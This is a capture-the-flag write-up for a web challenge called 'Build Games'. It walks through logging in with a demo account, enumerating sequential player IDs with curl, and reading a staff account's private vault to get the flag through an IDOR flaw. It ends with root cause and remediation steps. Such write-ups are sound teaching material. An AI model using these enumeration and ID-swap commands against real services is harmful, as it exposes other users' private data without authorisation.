# CTF Writeup — Build Games (100 points)

Category: Web  
Author: devjr  
Target: http://20.207.193.56:8081  
Date: 2026-12-27

## Flag

```
BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}
```

## Challenge description

```text
Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play.
Demo account: priya / priya123
Flag format: BYPASS_CTF{...}
http://20.207.193.56:8081
```

## Step 1 — Log in and map the site

```bash
curl -i http://20.207.193.56:8081/
# 200 OK — login form: POST /login (username, password)
```

Log in with the demo account:

```bash
curl -i -c cookies.txt -X POST \
  -d 'username=priya&password=priya123' \
  http://20.207.193.56:8081/login
# HTTP 302 -> /arcade
# Set-Cookie: bg.sid=s%3A<session-id>.<signature>; HttpOnly; SameSite=Lax
```

The `/arcade` page shows:

- User: **priya**, rank **#2**, best score **99,999,999**.
- "My player card" link: `/player/8` — so priya's ID is **8**.
- A game list (Granny 1, Archer Devta, Hill Climb) embedded from
  external sites via iframes — unrelated to the flag.
- A score-submission form (`POST /api/score`, labelled "Honour system")
  — this path did not lead to the flag.
- A leaderboard with **60 players**.

## Step 2 — The anomalous leaderboard entry

Eighteen players all show a best score of **99,999,999**. Among them,
one entry stands out:

```
#19  BuildGamesStaff  [private]    Favourite: —    Best: 999,999
```

Every other player's name is a link to `/player/<id>`, but
**BuildGamesStaff has no link at all** — only a "private" badge. The
interface hides the link, but that is a strong indicator that the data
still exists behind the same endpoint and is merely unprotected.

## Step 3 — Player-card structure

Probe existing IDs:

```bash
for id in 1 2 3 5 8 58 59 60 61; do
  curl -s -b cookies.txt http://20.207.193.56:8081/player/$id
done
```

Observed results:

| ID | Result |
|----|--------|
| `/player/1` | **BuildGamesStaff** — `staff` badge; flag in the "Private vault" section |
| `/player/2` | xXnoScopeXx — "Private locker for xXnoScopeXx — nothing shared here." |
| `/player/3` | pixelqueen — same "nothing shared here" text |
| `/player/5` | devjr — same |
| `/player/8` | priya (own card) — same |
| `/player/59`, `/player/60` | ordinary players — same |
| `/player/61` | 404 "No such player" |

So `/player/<id>` renders each player's "Private vault", but for
ordinary players it is empty filler text, while for the staff account
it contains the flag. The server only checks *authentication*
(being logged in) — it never checks *authorisation*: whether the
requested ID belongs to the logged-in user, or whether the target is a
staff account.

## Step 4 — Exploitation (IDOR)

```bash
# 1. Log in with the demo account
curl -s -c cookies.txt -X POST \
  -d 'username=priya&password=priya123' \
  http://20.207.193.56:8081/login

# 2. Request ID 1 (priya's ID is 8, but the server does not care)
curl -s -b cookies.txt http://20.207.193.56:8081/player/1
```

Relevant part of the response:

```html
<h2>BuildGamesStaff <span class="pill">staff</span></h2>
<div class="muted">player id 1 · joined 2026-12-27</div>
...
<h2>🔒 Private vault</h2>
<pre>Staff arcade master code: BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}</pre>
```

The flag itself names the bug: `1d0r_pl4y3r_l0ck3r_1d_sw4p` — "IDOR:
player locker ID swap", i.e. changing the player-card ID exposes other
players' (especially staff's) private lockers.

## Step 5 — Verification

- Logging in again and requesting `/player/1` returns the same flag
  every time (re-verified on 2026-12-27).
- IDs 1–60 all exist; ID 61 and above return 404.
- Without a session cookie, `/player/1` is not accessible — this is
  an authorisation failure *after* authentication, the classic
  **IDOR (Insecure Direct Object Reference)**.

## Root cause and remediation

- **Root cause:** the `/player/:id` endpoint validates the session but
  never authorises the requested object. IDs are sequential and
  predictable (1, 2, 3, ...), so enumeration is trivial.
- **Fix:**
  1. If the requested ID is the logged-in user's own, show the full
     card; for other players, show only public data and hide the
     "Private vault".
  2. Add a role check for staff accounts:
     `if (target.isStaff && !currentUser.isStaff) -> 403`.
  3. Use unguessable, random identifiers instead of sequential IDs —
     but this is defence-in-depth only; the real fix is server-side
     authorisation on every object access.
